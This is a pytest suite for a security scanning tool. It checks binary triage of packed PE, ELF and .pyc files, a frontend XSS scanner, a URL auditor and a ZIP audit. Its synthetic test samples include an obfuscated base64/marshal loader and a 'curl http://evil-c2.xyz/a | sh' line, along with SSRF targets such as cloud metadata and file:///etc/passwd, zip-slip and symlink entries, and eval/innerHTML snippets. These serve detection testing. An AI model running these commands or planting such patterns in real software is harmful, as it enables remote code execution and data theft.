"""
Tests for the REA / upload / URL-auditor upgrade.  Binary samples are synthesised in-test
(platform independent, no executable is ever run) so the suite passes on Windows, Linux and macOS.
"""
from __future__ import annotations

import asyncio
import base64
import io
import json
import os
import py_compile
import struct
import sys
import threading
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[1]
CODE = (ROOT / "demo_samples/vulnerable_app.py").read_text(encoding="utf-8")
SPEC = (ROOT / "demo_samples/vulnerable_openapi.yaml").read_text(encoding="utf-8")
REQS = (ROOT / "demo_samples/vulnerable_requirements.txt").read_text(encoding="utf-8")
b64 = lambda b: base64.b64encode(b).decode()


@pytest.fixture(scope="module")
def client():
    from backend.main import app
    with TestClient(app) as c:
        yield c


@pytest.fixture(autouse=True)
def _no_keys(monkeypatch):
    monkeypatch.setenv("GEMINI_API_KEY", "")
    monkeypatch.setenv("GROQ_API_KEY", "")
    monkeypatch.setattr("backend.agents.healer.load_dotenv", lambda *a, **k: None)


# --------------------------------------------------------------------------- synthetic binaries
def build_pe(sections: list[tuple[str, bytes, int]], dll_chars: int = 0x140, strings: bytes = b"", dll: bool = False) -> bytes:
    """Minimal valid PE32+ image: (name, raw bytes, characteristics) sections."""
    nsec, align = len(sections), 0x200
    hdr_size = 0x400
    opt = bytearray(240)
    struct.pack_into("<H", opt, 0, 0x20B)
    struct.pack_into("<I", opt, 16, 0x1000)                      # entry RVA
    struct.pack_into("<Q", opt, 24, 0x140000000)
    struct.pack_into("<H", opt, 70, dll_chars)
    struct.pack_into("<I", opt, 108, 16)                         # number of data dirs
    coff = struct.pack("<HHIIIHH", 0x8664, nsec, 0, 0, 0, 240, 0x2022 if dll else 0x22)
    body, headers, off = b"", b"", hdr_size
    for i, (name, raw, ch) in enumerate(sections):
        raw = raw + b"\0" * (-len(raw) % align)
        headers += name.encode().ljust(8, b"\0") + struct.pack("<IIIIIIHHI", len(raw), 0x1000 * (i + 1), len(raw), off, 0, 0, 0, 0, ch)
        body += raw
        off += len(raw)
    dos = bytearray(64); dos[:2] = b"MZ"; struct.pack_into("<I", dos, 0x3C, 0x40)
    pe = bytes(dos) + b"PE\0\0" + coff + bytes(opt) + headers
    return pe.ljust(hdr_size, b"\0") + body + strings


def build_elf(imports: list[str], gnu_stack_flags: int = 6) -> bytes:
    """Minimal ELF64 shared object with .dynsym/.dynstr importing the given symbols."""
    dynstr = b"\0" + b"\0".join(s.encode() for s in imports) + b"\0"
    offs, o = [], 1
    for s in imports:
        offs.append(o); o += len(s) + 1
    dynsym = b"\0" * 24 + b"".join(struct.pack("<IBBHQQ", off, 0x12, 0, 0, 0, 0) for off in offs)
    shstr = b"\0.dynsym\0.dynstr\0.shstrtab\0"
    n_dynsym, n_dynstr, n_shstr = shstr.index(b".dynsym"), shstr.index(b".dynstr"), shstr.index(b".shstrtab")
    ph_off, ph_size = 64, 56
    data_off = ph_off + ph_size
    pos_dynsym = data_off; pos_dynstr = pos_dynsym + len(dynsym); pos_shstr = pos_dynstr + len(dynstr)
    sh_off = pos_shstr + len(shstr)
    sh = lambda *a: struct.pack("<IIQQQQIIQQ", *a)
    shdrs = b"\0" * 64 + sh(n_dynsym, 11, 2, 0, pos_dynsym, len(dynsym), 2, 1, 8, 24) + sh(n_dynstr, 3, 2, 0, pos_dynstr, len(dynstr), 0, 0, 1, 0) + \
        sh(n_shstr, 3, 0, 0, pos_shstr, len(shstr), 0, 0, 1, 0)
    ehdr = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\0" * 8 + struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0x1000, ph_off, sh_off, 0, 64, ph_size, 1, 64, 4, 3)
    phdr = struct.pack("<IIQQQQQQ", 0x6474E551, gnu_stack_flags, 0, 0, 0, 0, 0, 16)
    return ehdr + phdr + dynsym + dynstr + shstr + shdrs


def make_pyc(src: str, tmp: Path, name: str = "m") -> bytes:
    f = tmp / f"{name}.py"; f.write_text(src)
    out = tmp / f"{name}.pyc"
    py_compile.compile(str(f), cfile=str(out), doraise=True)
    return out.read_bytes()


RAND = os.urandom(6000)
PACKED_PE = build_pe([("UPX0", RAND, 0xE0000080), (".text", b"\x90" * 400, 0x60000020)], strings=b"http://45.9.148.7/payload.bin\0AKIAABCDEFGHIJKLMNOP\0")


# =========================================================================== REA scanner
def test_entropy_function():
    from backend.scanners.binary_rea_scanner import entropy
    assert entropy(b"") == 0 and entropy(b"A" * 100) == 0
    assert entropy(bytes(range(256)) * 8) == pytest.approx(8.0, abs=0.01)


def test_pe_packed_malware_triage():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    r = BinaryREAScanner().analyze(PACKED_PE, "dropper.exe", ai=False)
    info, titles = r["info"], " | ".join(f["title"] for f in r["triage"]["flags"])
    assert info["format"] == "PE" and info["arch"] == "x86-64" and info["kind"] == "EXE"
    assert "Packer signature: UPX" in titles and "High-entropy section" in titles and "Writable + executable" in titles
    assert max(s["entropy"] for s in info["sections"]) > 7.2
    assert any(u["c2_suspicion"] and "raw IP host" in u["reasons"] for u in r["indicators"]["urls"])
    assert any(s["type"] == "AWS access key id" for s in r["indicators"]["secrets"])
    assert "AKIAABCDEFGHIJKLMNOP" not in json.dumps(r)            # secrets are masked in every output
    assert r["risk"]["score"] >= 70 and r["risk"]["verdict"] == "HIGH RISK"
    assert len(r["hashes"]["sha256"]) == 64 and "never executed" in r["safety"]


def test_pe_dll_detection_and_mitigations():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    r = BinaryREAScanner().analyze(build_pe([(".text", b"\xcc" * 600, 0x60000020)], dll_chars=0, dll=True), "x.dll", ai=False)
    assert r["info"]["kind"] == "DLL" and not r["info"]["mitigations"]["ASLR"]
    assert any("ASLR disabled" in f["title"] for f in r["triage"]["flags"])


def test_elf_dangerous_sinks_and_mitigations():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    r = BinaryREAScanner().analyze(build_elf(["strcpy", "sprintf", "system", "gets", "printf"], gnu_stack_flags=7), "libvuln.so", ai=False)
    syms = {s["symbol"]: s for s in r["sinks"]}
    assert {"strcpy", "sprintf", "system", "gets"} <= set(syms) and "printf" not in syms
    assert syms["gets"]["severity"] == "CRITICAL" and syms["system"]["cwe"] == "CWE-78"
    assert r["info"]["format"] == "ELF" and r["info"]["mitigations"]["NX (non-exec stack)"] is False
    assert any("NX" in f["title"] for f in r["triage"]["flags"]) and any("Stack canary" in f["title"] for f in r["triage"]["flags"])


def test_elf_with_win32_style_names_in_pe_strings():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    pe = build_pe([(".text", b"\x90" * 600, 0x60000020)], strings=b"WinExec\0URLDownloadToFileA\0WriteProcessMemory\0")
    r = BinaryREAScanner().analyze(pe, "a.exe", ai=False)
    assert {"WinExec", "URLDownloadToFileA", "WriteProcessMemory"} <= {s["symbol"] for s in r["sinks"]}


def test_pyc_disassembly_and_obfuscated_loader(tmp_path):
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    src = "import base64, marshal, os\nexec(marshal.loads(base64.b64decode('AAAA')))\nos.system('curl http://evil-c2.xyz/a | sh')\nTOKEN='ghp_' + 'x'\nAPI='AKIAABCDEFGHIJKLMNOP'\n"
    r = BinaryREAScanner().analyze(make_pyc(src, tmp_path), "stub.pyc", ai=False)
    info = r["info"]
    assert info["format"] == "PYC" and info["disassembly_available"] and len(info["disassembly"]) > 10
    assert {"exec", "loads", "system", "b64decode"} <= {c["name"].split(".")[-1] for c in info["py_calls"]}
    assert any("Obfuscated loader" in f["title"] for f in r["triage"]["flags"])
    assert any(u["c2_suspicion"] for u in r["indicators"]["urls"])
    assert any(s["type"] == "AWS access key id" for s in r["indicators"]["secrets"])
    assert r["risk"]["score"] >= 60 and "decompiled_source" in r["ai_report"]


def test_pyc_from_other_python_version_degrades_gracefully():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    fake = struct.pack("<H", 3413) + b"\r\n" + b"\0" * 12 + b"junk-not-marshal http://x.example.org/p"
    r = BinaryREAScanner().analyze(fake, "old.pyc", ai=False)
    assert r["info"]["format"] == "PYC" and r["info"]["disassembly_available"] is False
    assert r["info"]["python_version_approx"] == "3.8"
    assert any(u["url"].startswith("http://x.example.org") for u in r["indicators"]["urls"])


def test_rejects_unsupported_and_malformed_files():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner
    s = BinaryREAScanner()
    with pytest.raises(ValueError):
        s.analyze(b"hello world, plain text", "a.exe")
    with pytest.raises(ValueError):
        s.analyze(b"MZ" + b"\0" * 100, "trunc.exe")
    with pytest.raises(ValueError):
        s.analyze(b"", "empty.dll")


def test_ai_report_merges_llm_output_and_survives_llm_failure():
    from backend.scanners.binary_rea_scanner import BinaryREAScanner

    class GoodEngine:
        def complete_json(self, system, user, preferred="auto"):
            assert "never run" in system and "dropper.exe" in user
            return ({"summary": "LLM SUMMARY", "behavior_assessment": "downloads a payload", "decompiled_source": "int main(){}",
                     "remediation": ["block host"], "iocs": ["45.9.148.7"], "confidence": "high"}, {"provider": "gemini", "model": "gemini-3.5-flash-lite"})

    class BadEngine:
        def complete_json(self, *a, **k):
            raise RuntimeError("boom")
    r = BinaryREAScanner(GoodEngine()).analyze(PACKED_PE, "dropper.exe")
    assert r["ai_report"]["summary"] == "LLM SUMMARY" and r["ai_meta"]["provider"] == "gemini" and r["ai_report"]["remediation"] == ["block host"]
    r2 = BinaryREAScanner(BadEngine()).analyze(PACKED_PE, "dropper.exe")
    assert r2["ai_meta"]["provider"] == "offline" and r2["ai_report"]["remediation"]


def test_healer_complete_json_chain(monkeypatch):
    from backend.agents.healer import HealerEngine
    monkeypatch.setenv("GEMINI_API_KEY", "k-g")
    eng = HealerEngine()
    eng.transports["gemini"] = lambda *a: '{"summary": "ok"}'
    data, meta = eng.complete_json("sys", "user")
    assert data == {"summary": "ok"} and meta["provider"] == "gemini"
    eng.transports["gemini"] = lambda *a: "not json"
    data, meta = eng.complete_json("sys", "user")
    assert data is None and meta["provider"] == "offline"
    monkeypatch.setenv("GEMINI_API_KEY", "")
    assert HealerEngine().complete_json("s", "u")[0] is None


# =========================================================================== frontend scanner
JSX = '''import React from "react";
// el.innerHTML = ignored   (comment)
const KEY = "AKIAABCDEFGHIJKLMNOP";
export default function C({html, q}) {
  localStorage.setItem("auth_token", t);
  document.getElementById("a").innerHTML = q;
  eval(q);
  return <div><div dangerouslySetInnerHTML={{__html: html}} /><div dangerouslySetInnerHTML={{__html: "<b>static</b>"}} />
    <a href="https://x.example" target="_blank">x</a></div>;
}
'''


def test_frontend_scanner_rules():
    from backend.scanners.frontend_scanner import scan_frontend
    rep = scan_frontend(JSX, "C.jsx")
    rules = {f["rule_id"] for f in rep["findings"]}
    assert {"CG-FE-XSS-001", "CG-FE-XSS-002", "CG-FE-INJ-001", "CG-FE-STORE-001", "CG-FE-NAV-001", "CG-FE-SEC-001"} <= rules
    assert all(f["line"] != 2 for f in rep["findings"])                  # comment ignored
    assert [f["line"] for f in rep["findings"] if f["rule_id"] == "CG-FE-XSS-001"] == [8]   # literal __html not flagged
    assert "React" in rep["framework_hints"]
    assert "AKIAABCDEFGHIJKLMNOP" not in json.dumps(rep)


def test_frontend_scanner_clean_code_and_autofix():
    from backend.scanners.frontend_scanner import autofix_frontend, scan_frontend
    assert scan_frontend("export const A = () => <p>{text}</p>;\n", "A.jsx")["summary"]["total"] == 0
    fixed, applied = autofix_frontend('<a href="https://x" target="_blank">x</a>')
    assert 'rel="noopener noreferrer"' in fixed and applied
    assert scan_frontend(fixed, "a.html")["summary"]["total"] == 0


# =========================================================================== web auditor
class _H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path == "/openapi.json":
            body = json.dumps({"openapi": "3.0.0", "info": {"title": "Leaky", "version": "1"},
                               "paths": {"/users/{id}": {"get": {"parameters": [{"name": "id", "in": "path", "required": True, "schema": {"type": "integer"}}],
                                                                 "responses": {"200": {"description": "ok"}}}}}}).encode()
            ctype = "application/json"
        elif self.path == "/":
            body = b'<html><head><title>Demo</title></head><body><div id="__next"></div><script src="/_next/static/a.js"></script></body></html>'
            ctype = "text/html"
        else:
            self.send_response(404); self.end_headers(); return
        self.send_response(200)
        self.send_header("Content-Type", ctype); self.send_header("Server", "Apache/2.4.49"); self.send_header("X-Powered-By", "Express")
        self.send_header("Access-Control-Allow-Origin", "*"); self.send_header("Set-Cookie", "sid=abc; Path=/")
        self.end_headers(); self.wfile.write(body)


@pytest.fixture(scope="module")
def local_site():
    srv = HTTPServer(("127.0.0.1", 0), _H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


def test_url_auditor_finds_header_problems_stack_and_spec(local_site):
    from backend.scanners.web_auditor import audit_url
    a = audit_url(local_site + "/", allow_private=True)
    titles = " | ".join(c["title"] for c in a["header_checks"])
    assert a["status"] == 200 and a["header_grade"] in ("D", "F") and a["header_score"] < 60
    for needle in ("Site served over plain HTTP", "Content-Security-Policy missing", "Clickjacking protection missing", "Apache/2.4.49", "X-Powered-By", "Cookie 'sid'", "CORS: wildcard"):
        assert needle.lower() in titles.lower(), needle
    assert any(t["technology"] == "Next.js" for t in a["technologies"])
    assert a["api_spec"]["path"] == "/openapi.json" and a["openapi_report"]["score"] < 100
    assert a["tls"]["error"] == "not an HTTPS URL"


def test_url_auditor_blocks_ssrf_targets(local_site):
    from backend.scanners.web_auditor import AuditError, audit_url
    for bad in (local_site, "http://127.0.0.1:1", "http://169.254.169.254/latest/meta-data", "http://localhost", "http://[::1]/", "ftp://example.com", "file:///etc/passwd", "http://user:pw@example.com"):
        with pytest.raises(AuditError):
            audit_url(bad)


def test_header_analysis_good_site_scores_high():
    from backend.scanners.web_auditor import analyze_headers, header_score
    good = {"Strict-Transport-Security": "max-age=31536000; includeSubDomains", "Content-Security-Policy": "default-src 'self'; frame-ancestors 'none'",
            "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer", "Permissions-Policy": "camera=()"}
    score, grade = header_score(analyze_headers(good, True, ["sid=1; Secure; HttpOnly; SameSite=Lax"]))
    assert score == 100 and grade == "A"


def test_github_url_resolution(monkeypatch):
    from backend.scanners import web_auditor as W
    seen = []

    class R:
        status_code, url = 200, "https://raw.githubusercontent.com/x"
        def iter_content(self, n): yield b"print(1)\n"

    def fake_get(url, **k):
        seen.append(url); r = R(); r.url = url; return r
    monkeypatch.setattr(W.requests, "get", fake_get)
    g = W.fetch_github("https://github.com/o/r/blob/main/src/app.py")
    assert seen[-1] == "https://raw.githubusercontent.com/o/r/main/src/app.py" and g["kind"] == "file" and g["filename"] == "app.py"
    g = W.fetch_github("https://github.com/o/r")
    assert seen[-1] == "https://codeload.github.com/o/r/zip/HEAD" and g["kind"] == "repo"
    g = W.fetch_github("https://github.com/o/r/tree/dev")
    assert seen[-1].endswith("/zip/dev")
    for bad in ("https://evil.com/o/r", "http://github.com/o/r", "https://github.com.evil.com/o/r", "https://github.com/"):
        with pytest.raises(W.AuditError):
            W.fetch_github(bad)


# =========================================================================== project / ZIP audit
def make_zip(extra: dict[str, bytes] | None = None) -> bytes:
    z = io.BytesIO()
    with zipfile.ZipFile(z, "w") as f:
        f.writestr("proj/app.py", CODE)
        f.writestr("proj/web/App.jsx", JSX)
        f.writestr("proj/requirements.txt", REQS)
        f.writestr("proj/openapi.yaml", SPEC)
        f.writestr("proj/bin/stub.exe", PACKED_PE)
        f.writestr("proj/node_modules/lib.js", "eval(x)")
        f.writestr("../evil.py", "x = 1")
        for k, v in (extra or {}).items():
            f.writestr(k, v)
    return z.getvalue()


@pytest.fixture(scope="module")
def zip_report():
    from backend.project_audit import audit_zip
    return audit_zip(make_zip(), "proj.zip")


def test_zip_batch_audit(zip_report):
    r = zip_report
    assert r["totals"] == {"python_files": 1, "frontend_files": 1, "binaries": 1, "dependency_files": 1, "api_specs": 1, "other": 0}
    py = next(f for f in r["files"] if f["file"].endswith("app.py"))
    assert py["findings"] == 15 and py["after"] == 0 and py["verdict"] == "VERIFIED"
    assert next(f for f in r["files"] if f["file"].endswith("stub.exe"))["risk"] >= 70
    assert r["dependencies"]["total_vulnerabilities"] > 0 and r["api_specs"][0]["score"] == 9
    assert any("zip-slip" in s["reason"] for s in r["skipped"])
    assert not any("node_modules" in f["file"] for f in r["files"])
    assert r["severity_totals"]["CRITICAL"] > 0 and r["verified_count"] == 1


def test_zip_patched_archive_is_safe_and_complete(zip_report):
    z = zipfile.ZipFile(io.BytesIO(base64.b64decode(zip_report["patched_zip_b64"])))
    names = z.namelist()
    assert "CYBERGUARD_REPORT.json" in names and "proj/app.py" in names and "proj/bin/stub.exe" in names
    assert not any(".." in n for n in names)
    patched = z.read("proj/app.py").decode()
    import ast
    ast.parse(patched)
    from backend.scanners.sast_scanner import SASTScanner
    assert [f for f in SASTScanner().scan_source(patched, "app.py") if not f.suppressed] == []
    assert z.read("proj/bin/stub.exe") == PACKED_PE                       # binaries are never modified
    assert 'rel="noopener noreferrer"' in z.read("proj/web/App.jsx").decode()
    assert json.loads(z.read("CYBERGUARD_REPORT.json"))["patched_files"]


def test_zip_guards():
    from backend.project_audit import audit_zip
    with pytest.raises(ValueError):
        audit_zip(b"not a zip at all", "x.zip")
    big = io.BytesIO()
    with zipfile.ZipFile(big, "w") as f:
        for i in range(1600):
            f.writestr(f"f{i}.txt", "x")
    with pytest.raises(ValueError, match="entries"):
        audit_zip(big.getvalue(), "many.zip")
    link = io.BytesIO()
    with zipfile.ZipFile(link, "w") as f:
        zi = zipfile.ZipInfo("lnk.py"); zi.create_system = 3; zi.external_attr = (0o120777 << 16)
        f.writestr(zi, "/etc/passwd")
        f.writestr("ok.py", "x = 1\n")
    r = audit_zip(link.getvalue(), "l.zip")
    assert any("symlink" in s["reason"] for s in r["skipped"]) and [f["file"] for f in r["files"]] == ["ok.py"]


def test_upload_router_classification(tmp_path):
    from backend.project_audit import analyze_upload, classify
    assert classify("a.py", b"x") == "python" and classify("A.TSX", b"x") == "frontend" and classify("x.html", b"") == "frontend"
    assert classify("a.dll", PACKED_PE) == "binary" and classify("renamed.bin", PACKED_PE) == "binary" and classify("p.zip", b"PK\x03\x04") == "zip"
    assert classify("requirements.txt", b"") == "requirements" and classify("package.json", b"{}") == "package_json" and classify("spec.yaml", SPEC.encode()) == "openapi"
    assert classify("notes.txt", b"hello") == "unsupported"
    assert analyze_upload("a.py", CODE.encode())["sast"]["summary"]["total"] == 15
    assert analyze_upload("c.jsx", JSX.encode())["kind"] == "frontend"
    assert analyze_upload("m.pyc", make_pyc("import os\nos.system('ls')\n", tmp_path), None, False)["report"]["info"]["format"] == "PYC"
    with pytest.raises(ValueError):
        analyze_upload("bad.py", b"def x(:\n")
    with pytest.raises(ValueError):
        analyze_upload("a.docx", b"hello")


# =========================================================================== API + MCP
def test_api_upload_and_binary_endpoints(client):
    r = client.post("/api/analyze/upload", json={"filename": "dropper.exe", "content_b64": b64(PACKED_PE), "ai": False})
    assert r.status_code == 200 and r.json()["kind"] == "binary" and r.json()["report"]["risk"]["score"] >= 70
    r = client.post("/api/scan/binary", json={"filename": "libvuln.so", "content_b64": b64(build_elf(["strcpy", "system"])), "ai": False})
    assert r.status_code == 200 and {s["symbol"] for s in r.json()["sinks"]} == {"strcpy", "system"}
    assert client.post("/api/scan/binary", json={"filename": "x.exe", "content_b64": b64(b"plain text")}).status_code == 422
    assert client.post("/api/analyze/upload", json={"filename": "x.exe", "content_b64": "###"}).status_code in (200, 422)
    r = client.post("/api/analyze/upload", json={"filename": "proj.zip", "content_b64": b64(make_zip()), "ai": False})
    assert r.status_code == 200 and r.json()["report"]["patched_count"] >= 2


def test_api_frontend_url_and_github_endpoints(client):
    r = client.post("/api/scan/frontend", json={"code": JSX, "filename": "C.jsx"})
    assert r.status_code == 200 and r.json()["summary"]["total"] >= 5
    assert client.post("/api/audit/url", json={"url": "http://127.0.0.1:8000"}).status_code == 400
    assert client.post("/api/audit/url", json={"url": "http://169.254.169.254/"}).status_code == 400
    assert client.post("/api/audit/github", json={"url": "https://evil.example/o/r"}).status_code == 400


def test_mcp_registry_has_reverse_engineering_tools(client):
    names = {t["name"] for t in client.get("/api/mcp/manifest").json()["tools"]}
    assert {"reverse_engineer_binary", "scan_frontend_code", "audit_website", "audit_github_source", "audit_project_zip"} <= names
    r = client.post("/api/mcp/call", json={"tool": "reverse_engineer_binary", "arguments": {"content_base64": b64(PACKED_PE), "filename": "d.exe", "ai": False}})
    assert r.status_code == 200
    body = r.json()
    body = body.get("result", body)
    assert body["risk"]["score"] >= 70


def test_reverse_engineer_tool_path_confinement(tmp_path, monkeypatch):
    from backend import tools
    monkeypatch.setenv("CYBERGUARD_SCAN_ROOT", str(tmp_path))
    (tmp_path / "ok.exe").write_bytes(PACKED_PE)
    assert tools.reverse_engineer_binary(file_path="ok.exe", ai=False)["info"]["format"] == "PE"
    with pytest.raises(PermissionError):
        tools.reverse_engineer_binary(file_path="../../etc/passwd")
    with pytest.raises(ValueError):
        tools.reverse_engineer_binary()


def test_mcp_stdio_reverse_engineer_binary():
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client

    async def go():
        params = StdioServerParameters(command=sys.executable, args=["-m", "backend.mcp_server"], cwd=str(ROOT),
                                       env={**os.environ, "GEMINI_API_KEY": "", "GROQ_API_KEY": ""})
        async with stdio_client(params) as (r, w):
            async with ClientSession(r, w) as s:
                await s.initialize()
                names = {t.name for t in (await s.list_tools()).tools}
                res = await s.call_tool("reverse_engineer_binary", {"content_base64": b64(PACKED_PE), "filename": "d.exe", "ai": False})
                return names, json.loads(res.content[0].text)
    names, rep = asyncio.run(asyncio.wait_for(go(), 120))
    assert "reverse_engineer_binary" in names and rep["info"]["format"] == "PE" and rep["risk"]["score"] >= 70


# =========================================================================== dashboard
def test_dashboard_upload_flows(tmp_path):
    from streamlit.testing.v1 import AppTest
    at = AppTest.from_file(str(ROOT / "frontend/app.py"), default_timeout=300).run()
    assert not at.exception
    keys = {u.key for u in at.file_uploader}
    assert {"t1_up", "t2_up", "t3_up"} <= keys
    assert any(b.label.startswith("🔎 Audit URL") for b in at.button) and at.text_input(key="target_url") is not None

    def up(key, *files):
        next(u for u in at.file_uploader if u.key == key).set_value([(n, d, "application/octet-stream") for n, d in files])
        at.run()
        assert not at.exception, [e.value for e in at.exception]
    up("t1_up", ("stub.pyc", make_pyc("import os\nos.system('ls')\n", tmp_path)))
    assert at.session_state["up_res"]["kind"] == "binary"
    up("t1_up", ("dropper.exe", PACKED_PE))
    assert at.session_state["up_res"]["report"]["risk"]["score"] >= 70
    up("t1_up", ("C.jsx", JSX.encode()))
    assert at.session_state["up_res"]["kind"] == "frontend" and at.session_state["up_res"]["report"]["summary"]["total"] >= 5
    up("t1_up", ("proj.zip", make_zip()))
    assert at.session_state["up_res"]["report"]["patched_count"] >= 2
    up("t1_up", ("vulnerable_app.py", CODE.encode()))
    assert at.session_state["hv"]["certificate"]["verdict"] == "VERIFIED" and at.session_state["code_input"] == CODE
    up("t3_up", ("requirements.txt", REQS.encode()), ("package.json", b'{"dependencies": {"lodash": "4.17.15"}}'))
    assert at.session_state["osv"]["packages_scanned"] >= 13
    next(b for b in at.button if "Load ALL" in b.label).click().run()
    assert not at.exception and len(at.tabs) == 5
